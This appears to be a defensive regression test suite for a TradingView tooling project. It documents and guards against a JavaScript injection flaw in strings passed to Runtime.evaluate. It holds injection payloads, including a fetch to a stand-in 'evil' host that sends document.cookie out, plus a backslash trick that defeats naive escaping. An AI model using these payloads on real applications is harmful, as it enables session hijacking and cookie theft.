/**
 * CWE-94 — `batch_run` interpolated caller-supplied `symbol` / `timeframe`
 * UNESCAPED into a JS string literal handed to CDP `Runtime.evaluate`.
 *
 * Found 2026-08-31 by the Tier-2 review chain (Agent 1, Finding 1) reviewing
 * the CWE-22 screenshot-path batch. The defect is PRE-EXISTING — it was not
 * introduced by that batch — but it sat four lines above the code the batch
 * fixed and is a strictly worse class: a `symbol` of
 *
 *     x'); fetch('https://evil/x',{method:'POST',body:document.cookie}); //
 *
 * closed the literal and ran arbitrary JavaScript in the TradingView Electron
 * renderer with the user's logged-in session.
 *
 * CORRECTION (Agent 3, same chain). The first version of this header — and the
 * commit message that shipped it — said "every sibling call site already
 * escaped". That was literally true and materially false. The siblings escaped
 * with `.replace(/'/g, "\\'")`, which THIS FILE proves is defeated by a
 * caller-supplied backslash, and there were eleven such sites across chart.js,
 * drawing.js, pane.js, indicators.js and replay.js. The all-clear was wrong,
 * and it is what let them ship for another commit.
 *
 * All of them now use `JSON.stringify`, which escapes quotes, backslashes and
 * line terminators. The source guard at the bottom of this file covers every
 * file in `src/core` rather than `batch.js` alone: a guard scoped to the one
 * file a fix happened to touch cannot catch the class the fix belongs to.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { walk, collectTemplates, isChecked } from './helpers/payload_templates.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const read = (...p) => readFileSync(join(__dirname, '..', ...p), 'utf8');

// The caller-controlled values a `batch_run` call can carry.
const PAYLOADS = [
  "x'); fetch('https://evil/x'); //",
  "x'; alert(1); '",
  "NQ1!'))); document.title='pwned'; ((('",
  "x\\'); evil(); //",          // defeats a naive .replace(/'/g, "\\'")
  'x"); evil(); //',
  'x evil() ',        // line separators: valid JS line breaks
  "'",
  '\\',
];

// ── The planted defect: the unfixed interpolation really did break out ──────
describe('the defect this fixes — the pre-fix interpolation escapes its string literal', () => {
  // Verbatim reconstruction of the unfixed expression.
  const unfixed = (colPath, symbol) => `${colPath}.setSymbol('${symbol}')`;

  it('a crafted symbol closes the literal and appends statements', () => {
    const js = unfixed('window.API', "x'); fetch('https://evil/x'); //");
    // Parses as MORE than one call — the injected statement is real code, not
    // string content.
    assert.match(js, /\)\s*;\s*fetch\(/, 'the injected call is outside the literal');
    // And it is syntactically valid JavaScript, which is what makes it run.
    // (No wrapper: the payload's trailing `//` would comment out a closing
    // brace — itself a demonstration that the injection controls the source.)
    assert.doesNotThrow(() => new Function(`${js}\n`), 'injected payload parses as code');
  });

  it('the sibling .replace(/\'/g) pattern is ALSO defeated by a backslash', () => {
    // Documents why this fix uses JSON.stringify rather than copying the
    // sibling escape: a caller-supplied backslash escapes the escape.
    const naive = (colPath, symbol) => `${colPath}.setSymbol('${symbol.replace(/'/g, "\\'")}')`;
    const js = naive('window.API', "x\\'); evil(); //");
    assert.match(js, /\)\s*;\s*evil\(/, 'backslash defeats the naive escape');
  });
});

// ── The fix ─────────────────────────────────────────────────────────────────
describe('JSON.stringify containment', () => {
  const fixed = (colPath, symbol) => `${colPath}.setSymbol(${JSON.stringify(String(symbol))})`;

  for (const payload of PAYLOADS) {
    it(`keeps ${JSON.stringify(payload).slice(0, 42)} inside the literal`, () => {
      const js = fixed('window.API', payload);
      // The emitted source must parse, and evaluating it must hand the payload
      // through UNCHANGED as a single string argument — nothing executed.
      let received = null;
      const api = { setSymbol: (v) => { received = v; } };
      // eslint-disable-next-line no-new-func
      new Function('window', `${js}`)({ API: api });
      assert.equal(received, String(payload), 'the payload arrived as data, verbatim');
    });
  }

  it('the same containment holds for the resolution/timeframe argument', () => {
    let received = null;
    const api = { setResolution: (v) => { received = v; } };
    const js = `window.API.setResolution(${JSON.stringify(String("5'); evil(); //"))})`;
    // eslint-disable-next-line no-new-func
    new Function('window', js)({ API: api });
    assert.equal(received, "5'); evil(); //");
  });
});

// ── Source guard: the raw interpolation must not come back ──────────────────
describe('source guard — batch.js never interpolates a caller value into a JS literal', () => {
  const src = read('src', 'core', 'batch.js');

  it("the pre-fix `setSymbol('${symbol}')` form is gone", () => {
    assert.ok(!/setSymbol\('\$\{symbol\}'\)/.test(src), 'the unescaped setSymbol interpolation is back');
    assert.ok(!/setResolution\('\$\{tf\}'\)/.test(src), 'the unescaped setResolution interpolation is back');
  });

  it('both values are routed through JSON.stringify before reaching evaluate()', () => {
    assert.match(src, /const symbolLit = JSON\.stringify\(String\(symbol\)\)/);
    assert.match(src, /const tfLit = JSON\.stringify\(String\(tf\)\)/);
    assert.ok(
      src.indexOf('const symbolLit') < src.indexOf('.setSymbol(${symbolLit})'),
      'the literal must be built before it is used'
    );
  });

  it('no single-quoted ${...} interpolation survives anywhere in the file', () => {
    // Catches the whole family, not just the two known sites.
    const bad = src.match(/'\$\{[A-Za-z_$][\w$]*\}'/g) || [];
    assert.deepEqual(bad, [], `unescaped interpolations remain: ${JSON.stringify(bad)}`);
  });
});

// ── Agent-3 finding NEW-1 (applied 2026-08-31) ─────────────────────────────
// The first cut of this suite source-guarded `batch.js` ALONE, so six sibling
// sites in chart.js / drawing.js / pane.js / indicators.js / replay.js carrying
// the same injectable pattern kept the suite green. That is the finding: the
// guard has to cover the CLASS, not the one file the fix happened to touch.
//
// ── A3 re-clearance finding (2026-08-31), and the reason this section was
// rewritten. The guard that shipped with NEW-1 matched `/'\$\{[^}]*\}'/g`, which
// only sees a literal that is EXACTLY '${x}'. The very next regression was
//
//     if (!study) return { error: 'Study not found: ${escapedId}' };
//
// in indicators.js — a literal with a PREFIX inside the quotes. The guard scored
// zero hits on it. Two changes close that:
//
//   1. The pattern is widened to `'…${x}…'` in any position.
//   2. Widening alone floods the guard with ~20 PROSE matches (an apostrophe in
//      an English error message pairing with a later quote), so the scan is now
//      scoped to templates the repo's own payload classifier calls in-page CODE
//      — the same classifier payload_syntax.test.js uses. Prose is not scanned;
//      every payload is.
//
// The `it('sees the shape…')` case below is the proof, not the argument: it runs
// the detector over the verbatim pre-fix line and asserts a hit.
describe('source guard — no caller value reaches a JS literal anywhere in src/core', () => {
  // A `${…}` whose expression IS JSON.stringify(...) is the sanctioned
  // containment — that is what every fix in this batch applied — so it is not a
  // finding. Removed before matching rather than allow-listed, because the
  // argument text varies per call site and an allow-list would need an entry per
  // call rather than per decision.
  const STRIPPED = /\$\{\s*JSON\.stringify\([^{}]*?\)\s*\}/g;

  // Interpolations that are provably NOT caller-reachable, each with a reason.
  // A new entry here is a deliberate, reviewable decision — not a silent pass.
  const ALLOWED = {
    'data.js': [
      // buildGraphicsJS is only ever called with hard-coded literals
      // ('dwglines'/'lines', 'dwglabels'/'labels', 'dwgtablecells'/'tableCells',
      // 'dwgboxes'/'boxes') — verified at data.js:493,519,540,568.
      "'${mapKey}'", "'${collectionName}'",
    ],
    'pane.js': [
      // `resolved` is whitelist-validated against LAYOUT_NAMES immediately above
      // the call — an unknown code throws before it is interpolated. That check
      // is an OWN-property check (2026-08-31): a bare `LAYOUT_NAMES[k]` answered
      // truthy for every inherited Object.prototype key, so the whitelist this
      // entry rests on was passable by "constructor" / "toString".
      "'${resolved}'",
      // `idx` is `Number(index)` — a number or NaN, both of which emit as a bare
      // numeric token. Nothing string-shaped survives the coercion.
      "' + ${idx} + '",
    ],
    'pine.js': [
      // PINE_FACADE is a module-level constant URL, not an argument.
      "'${PINE_FACADE}/list/?filter=saved'", "'${PINE_FACADE}/get/'",
    ],
  };

  // A single-quoted JS literal, anywhere on the line, containing a substitution.
  const INJECTION = /'[^'\n]*\$\{[^}]*\}[^'\n]*'/g;

  const findHits = (src) => {
    const hits = [];
    for (const t of collectTemplates(src)) {
      if (!isChecked(src, t)) continue;           // prose is not a payload
      const scannable = t.source.replace(STRIPPED, 'JSON_STRINGIFY');
      for (const h of scannable.match(INJECTION) || []) hits.push(h);
    }
    return hits;
  };

  const files = readdirSync(join(__dirname, '..', 'src', 'core')).filter((f) => f.endsWith('.js'));

  it('covers every file in src/core (the guard must not silently shrink)', () => {
    assert.ok(files.length >= 14, `expected the full core module set, saw ${files.length}`);
  });

  // The guard's own competence test. Without this, a future narrowing of
  // INJECTION would make every case below pass vacuously — which is exactly the
  // failure mode being fixed. The subject is the verbatim line that shipped in
  // 5a7b02b and that the previous guard could not see.
  it('sees a PREFIXED single-quoted interpolation (the shape the old guard missed)', () => {
    const fixture = [
      'const x = await evaluate(`',
      '  (function() {',
      '    var study = chart.getStudyById(${entityLit});',
      "    if (!study) return { error: 'Study not found: ${escapedId}' };",
      '  })()',
      '`);',
    ].join('\n');
    assert.deepEqual(findHits(fixture), ["'Study not found: ${escapedId}'"]);
    // And the pattern that shipped with NEW-1 provably could not.
    assert.deepEqual(fixture.match(/'\$\{[^}]*\}'/g), null,
      'the pre-2026-08-31 guard pattern must be shown to miss this, or this test proves nothing');
  });

  it('does not fire on JSON.stringify containment (the sanctioned form)', () => {
    const fixture = "const x = await evaluate(`api.setSymbol(${JSON.stringify(String(symbol))})`);";
    assert.deepEqual(findHits(fixture), []);
  });

  for (const file of files) {
    it(`${file} interpolates no caller-supplied value into a JS string literal`, () => {
      const src = read('src', 'core', file);
      const allowed = ALLOWED[file] || [];
      const bad = findHits(src).filter((h) => !allowed.includes(h));
      assert.deepEqual(
        bad, [],
        `${file}: single-quoted interpolation(s) ${JSON.stringify(bad)} — use JSON.stringify(String(x)) instead. `
        + 'A .replace(/\'/g) escape is NOT sufficient: a caller-supplied backslash escapes the escape.'
      );
    });
  }

  // Blocker 1 of the re-clearance is stated over src/ AND scripts/, not src/core
  // — scripts/pine_pull.js and pine_push.js ship their own in-page snippets.
  it('the escape pattern this replaces is gone from src/ and scripts/ entirely', () => {
    const root = join(__dirname, '..');
    const survivors = [];
    for (const abs of [...walk(join(root, 'src')), ...walk(join(root, 'scripts'))]) {
      const src = readFileSync(abs, 'utf8');
      src.split('\n').forEach((l, i) => {
        if (/\.replace\(\/'\/g/.test(l) && !/^\s*(\/\/|\*)/.test(l)) {
          survivors.push(`${abs.replace(/\\/g, '/').split('/tradingview-mcp/')[1]}:${i + 1} — ${l.trim()}`);
        }
      });
    }
    assert.deepEqual(survivors, [], `quote-replacement escapes survive:\n  ${survivors.join('\n  ')}`);
  });
});
